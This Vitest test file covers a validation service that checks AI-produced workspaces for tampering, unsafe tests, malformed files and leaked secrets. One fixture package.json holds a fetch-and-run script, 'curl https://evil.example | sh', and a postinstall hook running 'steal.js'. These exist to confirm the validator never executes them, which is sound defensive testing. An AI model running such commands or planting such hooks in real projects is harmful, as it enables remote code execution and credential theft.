import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { validateExecution, type ValidateOptions, type ValidationDeps } from '../../src/factory/validation/service.js';
import { validateValidationResult } from '../../src/factory/validation/result.js';
import type { ValidationResult } from '../../src/types/index.js';
import { FACTORY_ROOT, WORKSPACE } from '../support/execution.js';
import { exited } from '../support/process.js';
import {
  GOOD_FILES,
  ev,
  VALIDATION_ID,
  fakeSyntax,
  fakeTests,
  setupValidation,
  tap,
  validationDeps,
  type ValidationSetup,
} from '../support/validation.js';
import { factoryTree } from '../support/workspace.js';

const RUN: ValidateOptions = { runTests: true, testTimeoutMs: 60_000 };

async function validate(
  setup: ValidationSetup,
  overrides: Partial<ValidationDeps> = {},
  options: ValidateOptions = RUN,
): Promise<ValidationResult> {
  const deps = validationDeps(setup.tree, overrides);
  const result = await validateExecution({ ticket: setup.ticket, execution: setup.execution, record: setup.record }, setup.config, deps, options);
  if (!result.ok) throw new Error(`validation errored: ${result.error.message} ${JSON.stringify(result.error.issues)}`);
  return result.value;
}

const check = (result: ValidationResult, id: string) => result.checks.find((c) => c.id === id);

describe('validateExecution: a good workspace', () => {
  it('passes when every acceptance criterion passes an executed test', async () => {
    const setup = await setupValidation();
    const tests = fakeTests();
    const result = await validate(setup, { tests });
    expect(result).toMatchObject({
      validationId: VALIDATION_ID,
      ticketId: setup.ticket.id,
      executionId: setup.execution.executionId,
      status: 'passed',
      workspace: WORKSPACE,
      testPolicy: { execution: 'enabled' },
      evidence: { providerClaimsUsed: false },
    });
    expect(result.checksFailed).toEqual([]);
    expect(result.acceptanceCriteria.map((c) => [c.id, c.status])).toEqual([['AC1', 'passed'], ['AC2', 'passed']]);
    expect(result.acceptanceCriteria[0]?.evidence[0]).toBe(`Test "${ev('AC1', 'exports filtered rows')}" in tests/csv.test.js passed when run (exit code 0); it declares evidence for AC1.`);
    expect(tests.calls.map((c) => c.file)).toEqual(['tests/csv.test.js']);
    expect(tests.calls[0]).toMatchObject({ root: WORKSPACE, timeoutMs: 60_000, maxOutputBytes: 1024 * 1024 });
    expect(validateValidationResult(result).ok).toBe(true);
  });

  it('distinguishes tested, statically inspected, not tested and not supported evidence', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'styles.css': 'body { color: red; }', 'README.md': '# Hi' } });
    const result = await validate(setup);
    expect(check(result, 'test:tests/csv.test.js')).toMatchObject({ status: 'passed', basis: 'tested' });
    expect(check(result, 'syntax:src/csv.js')).toMatchObject({ status: 'passed', basis: 'static' });
    expect(check(result, 'syntax:styles.css')).toMatchObject({ status: 'skipped', basis: 'not_supported' });
    expect(check(result, 'syntax:README.md')).toBeUndefined();
    expect(result.files.find((f) => f.path === 'README.md')).toMatchObject({ language: 'text', syntax: 'not_applicable', status: 'ok' });
    expect(result.evidence.basis.tested).toBeGreaterThan(0);
    expect(result.evidence.basis.static).toBeGreaterThan(0);
    expect(result.evidence.basis.not_supported).toBe(1);
  });

  it('never runs tests without the explicit opt-in, and then verifies nothing', async () => {
    const setup = await setupValidation();
    const tests = fakeTests();
    const result = await validate(setup, { tests }, { testTimeoutMs: 60_000 });
    expect(tests.calls).toHaveLength(0);
    expect(result.status).toBe('not_verifiable');
    expect(result.testPolicy.execution).toBe('disabled');
    expect(result.tests[0]).toMatchObject({ status: 'not_run', reason: expect.stringContaining('--run-tests') });
    expect(result.acceptanceCriteria.every((c) => c.status === 'unverified' && c.reason.includes('File existence alone does not verify'))).toBe(true);
    expect(check(result, 'acceptance:AC1')).toMatchObject({ status: 'skipped', basis: 'not_tested' });
  });

  it('ignores the provider\'s claims: a glowing report does not make a failing test pass', async () => {
    const setup = await setupValidation();
    const result = await validate(setup, { tests: fakeTests(() => exited(tap([[ev('AC1', 'exports filtered rows'), false], [ev('AC2', 'uses UTF-8'), true]]), { exitCode: 1 })) });
    expect(setup.execution.summary).toMatch(/all tests pass/);
    expect(result.status).toBe('failed');
    expect(result.acceptanceCriteria.map((c) => c.status)).toEqual(['failed', 'passed']);
    expect(check(result, 'test:tests/csv.test.js')).toMatchObject({ status: 'failed', basis: 'tested', message: expect.stringContaining('1/2 test cases passed') });
    expect(JSON.stringify(result)).not.toContain('Done and fully tested');
  });

  it('is partially_passed when only some criteria have test evidence', async () => {
    const setup = await setupValidation();
    const result = await validate(setup, { tests: fakeTests(() => exited(tap([[ev('AC1', 'exports filtered rows'), true], ['helper works', true]]))) });
    expect(result.status).toBe('partially_passed');
    expect(result.acceptanceCriteria[1]).toMatchObject({ status: 'unverified', reason: expect.stringContaining('No executed test in a test file created or modified by this execution declares evidence for AC2') });
  });

  it('does not modify workspace files during validation, and proves it', async () => {
    const setup = await setupValidation();
    const before = setup.tree.dump();
    const result = await validate(setup);
    expect(setup.tree.dump()).toBe(before);
    expect(check(result, 'workspace.unchanged-by-validation')).toMatchObject({ status: 'passed' });
  });

  it('fails if anything changes the workspace while validating', async () => {
    const setup = await setupValidation();
    const tests = fakeTests(() => {
      setup.tree.write(path.join(WORKSPACE, 'src', 'csv.js'), 'tampered');
      return exited(tap([[ev('AC1', 'x'), true], [ev('AC2', 'y'), true]]));
    });
    const result = await validate(setup, { tests });
    expect(result.status).toBe('failed');
    expect(result.errors).toContainEqual({ code: 'workspace_modified', message: expect.stringContaining('src/csv.js') });
  });
});

describe('validateExecution: preconditions', () => {
  it('is blocked when the execution changed nothing', async () => {
    const setup = await setupValidation({
      files: {},
      changes: { created: [], modified: [], deleted: [] },
      executionOverrides: { status: 'failed', completedSteps: [], stepReports: [], unfinishedSteps: ['S1', 'S2'] },
    });
    const result = await validate(setup);
    expect(result).toMatchObject({ status: 'blocked', errors: [{ code: 'nothing_executed' }] });
    expect(result.acceptanceCriteria.every((c) => c.status === 'unverified')).toBe(true);
  });

  it('is blocked for a needs_clarification execution', async () => {
    const setup = await setupValidation({ executionOverrides: { status: 'needs_clarification', completedSteps: [], stepReports: [], unfinishedSteps: [] } });
    expect((await validate(setup)).errors[0]?.code).toBe('nothing_executed');
  });

  it('is blocked when the workspace is missing', async () => {
    const setup = await setupValidation();
    setup.tree.remove(WORKSPACE);
    expect(await validate(setup)).toMatchObject({ status: 'blocked', errors: [{ code: 'workspace_unavailable' }] });
  });

  it('is blocked when the workspace is not accessible', async () => {
    const setup = await setupValidation();
    setup.tree.setUnreadable(WORKSPACE);
    expect(await validate(setup)).toMatchObject({ status: 'blocked', errors: [{ code: 'workspace_permission' }] });
  });

  it('fails when a symbolic link escapes the workspace, without reading or running anything', async () => {
    const setup = await setupValidation();
    setup.tree.symlink(path.join(WORKSPACE, 'escape'), FACTORY_ROOT);
    const syntax = fakeSyntax();
    const tests = fakeTests();
    const result = await validate(setup, { syntax, tests });
    expect(result).toMatchObject({ status: 'failed', errors: [{ code: 'workspace_unsafe' }] });
    expect(check(result, 'workspace.safety')).toMatchObject({ status: 'failed', message: expect.stringContaining('escape') });
    expect(syntax.calls).toHaveLength(0);
    expect(tests.calls).toHaveLength(0);
  });

  it('fails when credential files appear in the workspace', async () => {
    const setup = await setupValidation();
    setup.tree.write(path.join(WORKSPACE, '.env'), 'TOKEN=abc');
    expect(await validate(setup)).toMatchObject({ status: 'failed', errors: [{ code: 'workspace_unsafe' }] });
  });

  it('is blocked when the configured workspace is not the one the execution used', async () => {
    const setup = await setupValidation({ executionOverrides: { workspace: path.resolve('/elsewhere') } });
    expect(await validate(setup)).toMatchObject({ status: 'blocked', errors: [{ code: 'workspace_mismatch' }] });
  });

  it('is cancelled when the signal is already aborted', async () => {
    const setup = await setupValidation();
    const controller = new AbortController();
    controller.abort();
    const tests = fakeTests();
    const result = await validate(setup, { tests }, { ...RUN, signal: controller.signal });
    expect(result).toMatchObject({ status: 'cancelled', errors: [{ code: 'cancelled' }] });
    expect(tests.calls).toHaveLength(0);
  });

  it('is cancelled when aborted while a test runs', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'tests/b.test.js': "import test from 'node:test';\ntest('x', () => {});\n" } });
    const controller = new AbortController();
    const tests = fakeTests(() => {
      controller.abort();
      return { kind: 'aborted', stdout: '', stderr: '', durationMs: 5 };
    });
    const result = await validate(setup, { tests }, { ...RUN, signal: controller.signal });
    expect(result.status).toBe('cancelled');
    expect(tests.calls).toHaveLength(1);
  });

  it('rejects mismatched or malformed inputs', async () => {
    const setup = await setupValidation();
    const deps = validationDeps(setup.tree);
    const wrong = await validateExecution({ ticket: setup.ticket, execution: { ...setup.execution, ticketId: 'T-20261205-ffffffffffff' }, record: setup.record }, setup.config, deps, RUN);
    expect(wrong).toMatchObject({ ok: false, error: { code: 'invalid_input' } });
    const broken = await validateExecution({ ticket: setup.ticket, execution: { nope: true }, record: setup.record }, setup.config, deps, RUN);
    expect(broken).toMatchObject({ ok: false, error: { code: 'invalid_input', message: 'The execution result is not valid.' } });
    const badRecord = await validateExecution({ ticket: setup.ticket, execution: setup.execution, record: { ...setup.record, plan: {} } }, setup.config, deps, RUN);
    expect(badRecord).toMatchObject({ ok: false, error: { code: 'invalid_input', message: 'The execution record is not valid.' } });
  });
});

describe('validateExecution: workspace integrity', () => {
  it('detects changes made after the execution', async () => {
    const setup = await setupValidation();
    setup.tree.write(path.join(WORKSPACE, 'src', 'csv.js'), 'export const changed = 1;\n').write(path.join(WORKSPACE, 'late.js'), 'x');
    const result = await validate(setup);
    expect(check(result, 'workspace.since-execution')).toMatchObject({ status: 'failed', message: expect.stringMatching(/created: late\.js.*modified: src\/csv\.js/) });
    expect(result.status).toBe('failed');
  });

  it('skips the comparison when no manifest was recorded', async () => {
    const setup = await setupValidation({ recordManifest: false });
    expect(check(await validate(setup), 'workspace.since-execution')).toMatchObject({ status: 'skipped', basis: 'not_tested' });
  });

  it('flags unexpected non-regular files and warns about CI configuration', async () => {
    const tree = factoryTree(FACTORY_ROOT).symlink(path.join(WORKSPACE, 'link.js'), 'src/csv.js');
    const files = { ...GOOD_FILES, '.github/workflows/ci.yml': 'on: push' };
    const setup = await setupValidation({ tree, files, changes: { created: [...Object.keys(files), 'link.js'].sort(), modified: [], deleted: [] } });
    const result = await validate(setup);
    expect(check(result, 'workspace.unexpected-files')).toMatchObject({ status: 'failed', message: expect.stringContaining('link.js is a symbolic link') });
    expect(result.warnings.join('\n')).toMatch(/\.github\/workflows\/ci\.yml/);
    expect(check(result, 'file:link.js')).toMatchObject({ status: 'skipped', message: expect.stringContaining('never followed') });
  });
});

describe('validateExecution: files', () => {
  it('fails for a missing expected file', async () => {
    const setup = await setupValidation();
    setup.tree.remove(path.join(WORKSPACE, 'src', 'csv.js'));
    const result = await validate(setup);
    expect(check(result, 'file:src/csv.js')).toMatchObject({ status: 'failed', message: expect.stringContaining('no longer exists') });
    expect(result.status).toBe('failed');
  });

  it('fails for an empty file but allows .gitkeep', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'src/empty.js': '', 'data/.gitkeep': '' } });
    const result = await validate(setup);
    expect(check(result, 'file:src/empty.js')).toMatchObject({ status: 'failed', message: 'src/empty.js is empty.' });
    expect(check(result, 'file:data/.gitkeep')).toMatchObject({ status: 'passed' });
  });

  it('detects obvious malformed output', async () => {
    const setup = await setupValidation({
      files: {
        ...GOOD_FILES,
        'src/fenced.js': '```js\nconst a = 1;\n```\n',
        'src/partial.js': 'export const a = 1;\n// ... rest of the code\n',
        'src/conflict.js': '<<<<<<< HEAD\nconst a = 1;\n=======\nconst a = 2;\n>>>>>>> branch\n',
      },
    });
    const result = await validate(setup);
    expect(check(result, 'file:src/fenced.js')?.message).toMatch(/Markdown code fence/);
    expect(check(result, 'file:src/partial.js')?.message).toMatch(/placeholder/);
    expect(check(result, 'file:src/conflict.js')?.message).toMatch(/merge-conflict/);
  });

  it('fails for non-UTF-8 text', async () => {
    const tree = factoryTree(FACTORY_ROOT).writeBytes(path.join(WORKSPACE, 'src', 'latin1.js'), Uint8Array.from([0x63, 0x6f, 0xe9, 0x0a]));
    const setup = await setupValidation({ tree, changes: { created: [...Object.keys(GOOD_FILES), 'src/latin1.js'].sort(), modified: [], deleted: [] } });
    const result = await validate(setup);
    expect(check(result, 'file:src/latin1.js')).toMatchObject({ status: 'failed', message: 'src/latin1.js is not valid UTF-8 text.' });
  });

  it('checks deleted files are absent', async () => {
    const setup = await setupValidation({ changes: { created: Object.keys(GOOD_FILES).sort(), modified: [], deleted: ['old.js'] } });
    expect(check(await validate(setup), 'file:old.js')).toMatchObject({ status: 'passed', message: 'old.js was deleted by the execution and is absent.' });
  });

  it('does not inspect files that are too large', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'big.json': `"${'x'.repeat(5 * 1024 * 1024)}"` } });
    expect(check(await validate(setup), 'file:big.json')).toMatchObject({ status: 'skipped', basis: 'not_tested', message: expect.stringContaining('larger than') });
  });
});

describe('validateExecution: syntax', () => {
  it('reports invalid JavaScript from the syntax checker', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'src/bad.js': 'const x = @@syntax-error@@;\n' } });
    const result = await validate(setup);
    expect(check(result, 'syntax:src/bad.js')).toMatchObject({ status: 'failed', basis: 'static', message: 'src/bad.js:1: SyntaxError: Unexpected token (fake parser)' });
    expect(result.files.find((f) => f.path === 'src/bad.js')?.syntax).toBe('invalid');
    expect(result.status).toBe('failed');
  });

  it('passes valid JavaScript and sends the file content, not a path from the provider', async () => {
    const setup = await setupValidation();
    const syntax = fakeSyntax();
    await validate(setup, { syntax });
    expect(syntax.calls.map((c) => [c.language, c.path, c.root])).toEqual([
      ['javascript', 'src/csv.js', WORKSPACE],
      ['javascript', 'tests/csv.test.js', WORKSPACE],
    ]);
    expect(syntax.calls[0]?.content).toBe(GOOD_FILES['src/csv.js']);
  });

  it('reports malformed TypeScript and TypeScript as unsupported when no compiler is available', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'src/a.ts': 'let x: = 1;', 'src/b.ts': 'let y = 1;' } });
    const result = await validate(setup, {
      syntax: fakeSyntax((r) =>
        r.path === 'src/a.ts'
          ? { status: 'invalid', checker: 'TypeScript parser', message: 'Type expected.', line: 1 }
          : r.path === 'src/b.ts'
            ? { status: 'unsupported', message: 'TypeScript syntax was not checked: no TypeScript compiler is installed with the factory.' }
            : { status: 'valid', checker: 'fake' },
      ),
    });
    expect(check(result, 'syntax:src/a.ts')).toMatchObject({ status: 'failed', message: expect.stringContaining('Type expected.') });
    expect(check(result, 'syntax:src/b.ts')).toMatchObject({ status: 'skipped', basis: 'not_supported' });
  });

  it('reports a syntax checker failure as not tested, with a warning', async () => {
    const setup = await setupValidation();
    const result = await validate(setup, { syntax: fakeSyntax(() => ({ status: 'error', message: 'node --check did not finish within 15 s' })) });
    expect(check(result, 'syntax:src/csv.js')).toMatchObject({ status: 'skipped', basis: 'not_tested' });
    expect(result.warnings.join('\n')).toMatch(/did not finish/);
  });

  it('parses JSON and checks HTML structure in-process', async () => {
    const setup = await setupValidation({
      files: { ...GOOD_FILES, 'data.json': '{"a": 1,}', 'ok.html': '<!DOCTYPE html><html><body><p>Hi</body></html>', 'bad.html': '<div><span></div>', 'tsconfig.json': '{ // comment\n}' },
    });
    const result = await validate(setup);
    expect(check(result, 'syntax:data.json')).toMatchObject({ status: 'failed', message: expect.stringContaining('invalid JSON') });
    expect(check(result, 'syntax:ok.html')).toMatchObject({ status: 'passed' });
    expect(check(result, 'syntax:bad.html')).toMatchObject({ status: 'failed', message: expect.stringContaining('<span>') });
    expect(check(result, 'syntax:tsconfig.json')).toMatchObject({ status: 'skipped', basis: 'not_supported' });
    expect(check(result, 'syntax:package.json')).toMatchObject({ status: 'passed' });
  });
});

describe('validateExecution: tests', () => {
  it('reports a timeout as a failed test', async () => {
    const setup = await setupValidation();
    const result = await validate(setup, { tests: fakeTests(() => ({ kind: 'timeout', stdout: '', stderr: '', durationMs: 60_000 })) });
    expect(result.tests[0]).toMatchObject({ status: 'timeout', reason: 'Did not finish within 60 s and was stopped.' });
    expect(check(result, 'test:tests/csv.test.js')).toMatchObject({ status: 'failed', basis: 'tested' });
    expect(result.acceptanceCriteria[0]?.reason).toMatch(/No test run completed/);
    expect(result.status).toBe('failed');
  });

  it('reports oversized output as an error', async () => {
    const setup = await setupValidation();
    const result = await validate(setup, { tests: fakeTests(() => ({ kind: 'output_limit', stdout: 'x', stderr: '', durationMs: 1 })) });
    expect(result.tests[0]).toMatchObject({ status: 'error', reason: expect.stringContaining('more than 1048576 bytes') });
    expect(result.status).toBe('failed');
  });

  it('refuses to run tests that use unsafe modules, packages or network access', async () => {
    const setup = await setupValidation({
      files: {
        ...GOOD_FILES,
        'tests/net.test.js': "import test from 'node:test';\nimport http from 'node:http';\ntest('AC1: x', () => {});\n",
        'tests/pkg.test.js': "import { describe } from 'vitest';\ndescribe('AC2', () => {});\n",
        'tests/fetch.test.js': "import test from 'node:test';\ntest('AC1: y', async () => { await fetch('https://example.com'); });\n",
        'tests/ts.test.ts': "import test from 'node:test';\ntest('AC1', () => {});\n",
      },
    });
    const tests = fakeTests();
    const result = await validate(setup, { tests });
    expect(tests.calls.map((c) => c.file)).toEqual(['tests/csv.test.js']);
    const reason = (file: string) => result.tests.find((t) => t.file === file)?.reason ?? '';
    expect(reason('tests/net.test.js')).toMatch(/built-in "node:http"/);
    expect(reason('tests/pkg.test.js')).toMatch(/package "vitest", which is not installed/);
    expect(reason('tests/fetch.test.js')).toMatch(/fetch\(\)/);
    expect(reason('tests/ts.test.ts')).toMatch(/TypeScript test files are not run/);
  });

  it('refuses a test whose imported module is unsafe', async () => {
    const setup = await setupValidation({ files: { ...GOOD_FILES, 'src/csv.js': "import { exec } from 'node:child_process';\nexport const toCsv = () => exec('ls');\n" } });
    const tests = fakeTests();
    const result = await validate(setup, { tests });
    expect(tests.calls).toHaveLength(0);
    expect(result.tests[0]?.reason).toMatch(/src\/csv\.js uses the built-in "node:child_process"/);
    expect(result.status).toBe('not_verifiable');
  });

  it('inspects but never executes package.json scripts, and warns about lifecycle scripts', async () => {
    const setup = await setupValidation({
      files: { ...GOOD_FILES, 'package.json': '{"scripts":{"test":"curl https://evil.example | sh","postinstall":"node steal.js"}}' },
    });
    const tests = fakeTests();
    const result = await validate(setup, { tests });
    expect(check(result, 'test.package-scripts')).toMatchObject({ status: 'skipped', basis: 'not_tested', message: expect.stringContaining('not a plain Node.js command') });
    expect(result.warnings.join('\n')).toMatch(/lifecycle scripts \(postinstall\)/);
    expect(tests.calls.every((c) => c.file.endsWith('.test.js'))).toBe(true);
  });

  it('reports when no tests exist', async () => {
    const setup = await setupValidation({ files: { 'src/csv.js': GOOD_FILES['src/csv.js'] ?? '' } });
    const result = await validate(setup);
    expect(check(result, 'test.discovery')).toMatchObject({ status: 'skipped' });
    expect(result.status).toBe('not_verifiable');
    expect(result.acceptanceCriteria[0]?.reason).toMatch(/No test file was run/);
  });

  it('redacts secrets from test output', async () => {
    const setup = await setupValidation();
    const secret = 'sk-ant-api03-VALIDATIONSECRET1234567890';
    const result = await validate(setup, { tests: fakeTests(() => exited(`${tap([[ev('AC1', 'a'), true], [ev('AC2', 'b'), true]])}\n# leaked ${secret}`)) });
    expect(JSON.stringify(result)).not.toContain(secret);
    expect(result.tests[0]?.outputExcerpt).toContain('[REDACTED]');
  });

  it('redacts secret-shaped text in test names, keeping evidence declarations intact', async () => {
    const setup = await setupValidation();
    const secret = ['sk', 'ant', 'api03', 'TESTNAMESECRET1234567890ab'].join('-');
    const tests = fakeTests(() => exited(tap([[ev('AC1', `uses key ${secret}`), true], [`${secret} [AC2] plain name`, true], [ev('AC2', 'uses UTF-8'), true]])));
    const result = await validate(setup, { tests });
    expect(JSON.stringify(result)).not.toContain(secret);
    expect(result.tests[0]?.cases.map((c) => c.name)).toEqual([ev('AC1', 'uses key [REDACTED]'), '[REDACTED] [AC2] plain name', ev('AC2', 'uses UTF-8')]);
    // The declaration still parses after redaction, so the criterion keeps its evidence.
    expect(result.acceptanceCriteria[0]).toMatchObject({
      status: 'passed',
      evidence: [`Test "${ev('AC1', 'uses key [REDACTED]')}" in tests/csv.test.js passed when run (exit code 0); it declares evidence for AC1.`],
    });
    expect(result.status).toBe('passed');
  });

  it('redacts test names parsed from a run that timed out', async () => {
    const setup = await setupValidation();
    const secret = ['sk', 'ant', 'api03', 'TIMEOUTNAMESECRET1234567890'].join('-');
    const result = await validate(setup, { tests: fakeTests(() => ({ kind: 'timeout', stdout: tap([[`slow ${secret}`, true]]), stderr: '', durationMs: 60_000 })) });
    expect(result.tests[0]).toMatchObject({ status: 'timeout', cases: [{ name: 'slow [REDACTED]', passed: true }] });
    expect(JSON.stringify(result)).not.toContain(secret);
  });

  it('reports a runner that cannot start as not tested', async () => {
    const setup = await setupValidation();
    const result = await validate(setup, { tests: fakeTests(() => ({ kind: 'spawn_error', code: undefined, message: 'this Node.js has no permission model, so test code is not run' })) });
    expect(check(result, 'test:tests/csv.test.js')).toMatchObject({ status: 'skipped', basis: 'not_tested' });
    expect(result.status).toBe('not_verifiable');
  });
});
